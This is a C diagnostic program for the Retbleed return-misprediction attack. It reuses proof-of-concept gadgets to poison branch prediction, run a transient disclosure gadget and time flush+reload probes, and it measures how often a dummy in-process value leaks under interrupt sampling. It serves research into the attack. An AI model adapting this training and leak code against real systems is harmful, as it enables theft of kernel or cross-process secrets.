// SPDX-License-Identifier: GPL-3.0-only
/* Diagnostic for retbleed under the PMI sampler (core 3, period 50,000).
 *
 * Gadget/templates/attack blobs are copied verbatim from ret_bti.c. This
 * measures whether the speculative gadget actually fires per round: right
 * after the attack sequence it does ONE timed reload of slot 10 (the
 * "secret" slot the gadget touches) and slot 13 (never touched by anyone).
 * No full reload scan, so the only sub-70 cycles readings come from the
 * transient encode itself.
 *
 * usage: taskset -c N ./diag_ret [rounds] [train_n] [mode] [delay_cycles]
 *   rounds  default 999
 *   train_n default 3 (upstream training count per round)
 *   mode    0 = upstream order: train -> flush RB -> attack (train rdi=2)
 *           1 = flush first, then train immediately before the attack
 *               (train rdi=33: reads RB+0x21000, outside the 16-slot probe
 *               window, so training cannot warm the probe array)
 *           2 = mode 0 + spin for delay_cycles between the attack and the
 *               single timed reload of slot 10 (decay-curve sweep)
 *   delay_cycles default 0 (mode 2 only)
 */
#include "common.h"
#include <string.h>
#include <stdlib.h>

#define SECRET 10
#define CTL 13
#define THRESH 70

#define RB_PTR 0x13000000
#define RB_STRIDE_BITS 12
#define RB_SLOTS 0x10

#define BR_SRC1 0x120000000
#define BR_SRC2 0x100200000

typedef unsigned long u64;
typedef unsigned char u8;

// discloure gadget. leak content of "rdi", which is number 0 -- RB_SLOTS
void train_dst();
asm(
    ".align 0x1000\n\t"
    "train_dst:\n\t"
    "shl $" xstr(RB_STRIDE_BITS) ", %rdi\n\t"
                                 "mov " xstr(RB_PTR) "(%rdi), %rax\n\t"
                                                     "lfence\n\t" // stop here when speculating ;)
                                                     "jmp flush\n\t");

// the spec_dst is the real path. we want to land at train_dst instead of here
// to have a successful misprediction.
void spec_dst();
asm(
    ".align 0x1000\n\t"
    "spec_dst:\n\t"
    "lfence\n\t" // stop here when speculating ;)
    "jmp reload\n\t");

// second gadget copy for the mode-1 post-flush retrain: identical to
// train_dst except it returns to flush2, so both training sites can coexist.
void train_dst2();
asm(
    ".align 0x1000\n\t"
    "train_dst2:\n\t"
    "shl $" xstr(RB_STRIDE_BITS) ", %rdi\n\t"
                                 "mov " xstr(RB_PTR) "(%rdi), %rax\n\t"
                                                     "lfence\n\t" // stop here when speculating ;)
                                                     "jmp flush2\n\t");

void br_src_training_tmpl_end();
void br_src_training_tmpl();
asm(
    ".align 0x80000\n\t"
    "br_src_training_tmpl:\n\t"
    "mfence\n\t"
    "nop\n\t"
    "jmp *(%r8)\n\t"
    "br_src_training_tmpl_end:\n\t");

void br_src_mispredict_tmpl_end();
void br_src_mispredict_tmpl();
asm(
    ".align 0x80000\n\t"
    "br_src_mispredict_tmpl:\n\t"
    "mfence\n\t"
    "nop\n\t" // magic ;)
    "push (%r8)\n\t"
    "ret\n\t"
    "br_src_mispredict_tmpl_end:\n\t");

// somehow adding more does not improve results. 29 works well on Coffee Lake
#define RET_PATH_LENGTH 29
#define TRAIN_PATH 0x280000

static inline u64 timed_load(volatile u8 *p)
{
    u64 t0 = rdtsc();
    *(volatile unsigned char *)p;
    return rdtscp() - t0;
}

static inline u64 tsc_raw(void)
{
    unsigned int lo, hi;
    asm volatile("rdtsc" : "=a"(lo), "=d"(hi));
    return ((u64)hi << 32) | lo;
}

int main(int argc, char *argv[])
{
    long rounds = argc > 1 ? atol(argv[1]) : 999;
    long train_n = argc > 2 ? atol(argv[2]) : 3;
    int mode = argc > 3 ? atoi(argv[3]) : 0;
    long delay = argc > 4 ? atol(argv[4]) : 0;

    MAP_OR_DIE((u8 *)RB_PTR, 1 << 21, PROT_RW, MMAP_FLAGS | MAP_HUGETLB, -1, 0);
    u64 ret_path[RET_PATH_LENGTH] = {0};
    u64 dst_ptr = 0;
    u64 br_src_training_sz = br_src_training_tmpl_end - br_src_training_tmpl;
    u64 br_src_mispredict_sz = br_src_mispredict_tmpl_end - br_src_mispredict_tmpl;

    MAP_OR_DIE((u8 *)(TRAIN_PATH & ~0xfff), 0x1000, PROT_RWX, MMAP_FLAGS, -1, 0);
    memcpy((u8 *)TRAIN_PATH, "\xc3", 1); // ret;
    MAP_OR_DIE((u8 *)(BR_SRC1 & ~0xfff), PG_ROUND(br_src_training_sz), PROT_RWX, MMAP_FLAGS, -1, 0);
    MAP_OR_DIE((u8 *)(BR_SRC2 & ~0xfff), PG_ROUND(br_src_mispredict_sz), PROT_RWX, MMAP_FLAGS, -1, 0);
    memcpy((u8 *)BR_SRC1, br_src_training_tmpl, br_src_training_sz);
    memcpy((u8 *)BR_SRC2, br_src_mispredict_tmpl, br_src_mispredict_sz);

    u64 imm10 = 0, imm10b = 0, imm13 = 0, pmi_rounds = 0, sum = 0, mx = 0, min10 = ~0ull;
    u64 n100 = 0, n150 = 0, sum10 = 0;
    /* mode 4 counters: PoC-replica round with PMI attribution */
    u64 scan_ok = 0, scan_ok_pmi = 0, scan_ok_nopmi = 0, scan_fail_pmi = 0;
    u64 scan_fail_nopmi = 0, train_stall = 0;
    /* mode 9 counters: per-round PMI-in-spin attribution */
    u64 n_pmi = 0, n_nopmi = 0, ok_pmi = 0, ok_nopmi = 0;

    for (long i = 0; i < rounds; ++i) {
        u64 t0 = rdtsc();
        int pmi_in_spin = 0;

        for (int j = 0; j < RET_PATH_LENGTH; ++j)
            ret_path[j] = TRAIN_PATH;
        long trdi = (mode == 1) ? 33 : 2;

        if (mode != 1) {
            dst_ptr = (u64)train_dst;
            for (int j = 0; j < train_n; ++j) {
                asm(
                    "mov %0, %%r8\n\t"
                    "mov %[trdi], %%rdi\n\t"
                    "pushq %[br_src]\n\t"
                    "mov %[retp], %%r10 \n\t"
                    ".rept " xstr(RET_PATH_LENGTH) "\n\t"
                                                   "pushq (%%r10)\n\t"
                                                   "add $8, %%r10\n\t"
                                                   ".endr\n\t"
                                                   "ret\n\t" ::"r"(&dst_ptr),
                    [trdi] "r"(trdi),
                    [retp] "r"(ret_path), [br_src] "r"(BR_SRC1) : "rax", "rdi", "r8", "r10");
                // come back here from train_dst
                asm("flush:lfence");
            }
        }

        dst_ptr = (u64)spec_dst;
        flush_range(RB_PTR, 1 << RB_STRIDE_BITS, RB_SLOTS);

        if (mode == 1) {
            // fresh retrain right before the attack: re-poison the aliased
            // BTB slot inside the same inter-PMI window that the attack runs
            // in. rdi=33 reads RB+0x21000, outside the 16-slot probe window.
            dst_ptr = (u64)train_dst2;
            for (int j = 0; j < train_n; ++j) {
                asm(
                    "mov %0, %%r8\n\t"
                    "mov %[trdi], %%rdi\n\t"
                    "pushq %[br_src]\n\t"
                    "mov %[retp], %%r10 \n\t"
                    ".rept " xstr(RET_PATH_LENGTH) "\n\t"
                                                   "pushq (%%r10)\n\t"
                                                   "add $8, %%r10\n\t"
                                                   ".endr\n\t"
                                                   "ret\n\t" ::"r"(&dst_ptr),
                    [trdi] "r"(trdi),
                    [retp] "r"(ret_path), [br_src] "r"(BR_SRC1) : "rax", "rdi", "r8", "r10");
                asm("flush2:lfence");
            }
            dst_ptr = (u64)spec_dst;
        }

        u64 t_train_end = tsc_raw();

        asm(
            "mov %0, %%r8\n\t"
            "mov $" xstr(SECRET) ", %%rdi\n\t"
                                 "pushq %[br_src]\n\t"
                                 "mov %[retp], %%r10 \n\t"
                                 ".rept " xstr(RET_PATH_LENGTH) "\n\t"
                                                                "pushq (%%r10)\n\t"
                                                                "add $8, %%r10\n\t"
                                                                ".endr\n\t"
            "ret\n\t" ::"r"(&dst_ptr),
            [retp] "r"(ret_path), [br_src] "r"(BR_SRC2) : "rax", "rdi", "r8", "r10");
        asm("reload:lfence");

        if (mode == 4 || mode == 5) {
            /* PoC-replica scan with PMI attribution, no immediate read:
             * any pre-scan touch of slot 10 would warm it and destroy the
             * measurement. Mode 5 reads slot 10 FIRST instead of 11th. */
            u64 t_att = tsc_raw();
            int pm_in_window = 0, pm_in_train = (t_att - t_train_end) > 15000;
            if (pm_in_train) train_stall++;
            u64 dt10 = ~0ull;
            u64 prev = tsc_raw();
            for (int k = 0; k < RB_SLOTS; ++k) {
                int c = (k * 17 + 64) & (RB_SLOTS - 1);
                if (mode == 5 && k == 0)
                    c = SECRET;
                if (mode == 5 && c == SECRET && k != 0)
                    continue;
                volatile u8 *p = (u8 *)RB_PTR + (c << RB_STRIDE_BITS);
                u64 a = rdtsc();
                *(volatile unsigned char *)p;
                u64 dt = rdtscp() - a;
                u64 now = tsc_raw();
                if (now - prev > 8000)
                    pm_in_window = 1;
                prev = now;
                if (c == SECRET)
                    dt10 = dt;
            }
            int s_ok = dt10 < THRESH;
            if (s_ok) {
                scan_ok++;
                if (pm_in_window) scan_ok_pmi++;
                else scan_ok_nopmi++;
            } else {
                if (pm_in_window) scan_fail_pmi++;
                else scan_fail_nopmi++;
            }
            u64 el = rdtsc() - t0;
            sum += el;
            if (el > mx) mx = el;
            if (dt10 < min10) min10 = dt10;
            continue;
        }

        if (mode == 6) {
            /* delay, then untimed cold fills of slots 0..9, then one timed
             * read of slot 10: splits pure-delay decay from intervening
             * memory traffic. */
            u64 spin_until = tsc_raw() + delay;
            while (tsc_raw() < spin_until)
                ;
            for (int k = 0; k < SECRET; ++k)
                *(volatile unsigned char *)((u8 *)RB_PTR + (k << RB_STRIDE_BITS));
            u64 d10 = timed_load((volatile u8 *)(RB_PTR + (SECRET << RB_STRIDE_BITS)));
            if (d10 < THRESH) scan_ok++;
            if (d10 < min10) min10 = d10;
            sum10 += d10;
            u64 el = rdtsc() - t0;
            sum += el;
            if (el > mx) mx = el;
            continue;
        }

        if (mode == 2 || mode == 3 || mode == 7 || mode == 8 || mode == 9) {
            u64 spin_until = tsc_raw() + delay;
            if (mode == 7) {
                /* keep the RB 2M TLB entry warm through the window */
                u64 next_touch = tsc_raw();
                while (tsc_raw() < spin_until) {
                    if (tsc_raw() > next_touch) {
                        *(volatile unsigned char *)(RB_PTR + (15 << RB_STRIDE_BITS));
                        next_touch = tsc_raw() + 2048;
                    }
                }
            } else if (mode == 8) {
                /* kernel entries without the NMI handler's MSR writes */
                u64 next_call = tsc_raw();
                while (tsc_raw() < spin_until) {
                    if (tsc_raw() > next_call) {
                        getpid();
                        next_call = tsc_raw() + 2048;
                    }
                }
            } else if (mode == 9) {
                /* per-round PMI attribution: detect the NMI as a >3k stall
                 * between consecutive rdtsc reads, then split survival. */
                u64 last = tsc_raw();
                for (;;) {
                    u64 now = tsc_raw();
                    if (now - last > 3000)
                        pmi_in_spin = 1;
                    last = now;
                    if (now >= spin_until)
                        break;
                }
            } else {
                while (tsc_raw() < spin_until)
                    ;
            }
        }
        u64 d10 = timed_load((volatile u8 *)(RB_PTR + (SECRET << RB_STRIDE_BITS)));
        u64 d10b = timed_load((volatile u8 *)(RB_PTR + (SECRET << RB_STRIDE_BITS)));
        u64 d13 = timed_load((volatile u8 *)(RB_PTR + (CTL << RB_STRIDE_BITS)));

        u64 el = rdtsc() - t0;
        sum += el;
        if (el > mx) mx = el;
        if (el > 30000) pmi_rounds++;
        if (d10 < min10) min10 = d10;
        if (d10 < THRESH) imm10++;
        if (d10b < THRESH) imm10b++;
        if (d10 < 100) n100++;
        if (d10 < 150) n150++;
        sum10 += d10;
        if (d13 < THRESH) imm13++;
        if (mode == 9) {
            if (pmi_in_spin) {
                n_pmi++;
                if (d10 < THRESH) ok_pmi++;
            } else {
                n_nopmi++;
                if (d10 < THRESH) ok_nopmi++;
            }
        }
    }
    printf("rounds=%ld train_n=%ld mode=%d delay=%ld imm10=%lu (%.1f%%) "
           "imm10b=%lu (%.1f%%) lt100=%lu lt150=%lu avg10=%lu min10=%lu "
           "imm13=%lu avg_round=%lu max_round=%lu pmi_rounds=%lu\n",
           rounds, train_n, mode, delay, imm10, 100.0 * imm10 / rounds,
           imm10b, 100.0 * imm10b / rounds,
           n100, n150, sum10 / (rounds ? rounds : 1), (unsigned long)min10,
           imm13, sum / rounds, (unsigned long)mx, pmi_rounds);
    if (mode == 4 || mode == 5) {
        printf("scan_ok=%lu (%.1f%%) ok_nopmi=%lu ok_pmi=%lu fail_nopmi=%lu "
               "fail_pmi=%lu train_stall=%lu\n",
               scan_ok, 100.0 * scan_ok / rounds,
               scan_ok_nopmi, scan_ok_pmi, scan_fail_nopmi, scan_fail_pmi,
               train_stall);
    }
    if (mode == 6) {
        printf("delay=%ld coldfills10 then slot10: ok=%lu (%.1f%%) avg10=%lu "
               "min10=%lu\n",
               delay, scan_ok, 100.0 * scan_ok / rounds,
               sum10 / (rounds ? rounds : 1), (unsigned long)min10);
    }
    if (mode == 9) {
        printf("delay=%ld rounds_with_pmi=%lu (ok=%lu, %.1f%%) "
               "rounds_without_pmi=%lu (ok=%lu, %.1f%%)\n",
               delay, n_pmi, ok_pmi, n_pmi ? 100.0 * ok_pmi / n_pmi : 0.0,
               n_nopmi, ok_nopmi,
               n_nopmi ? 100.0 * ok_nopmi / n_nopmi : 0.0);
    }
    return 0;
}
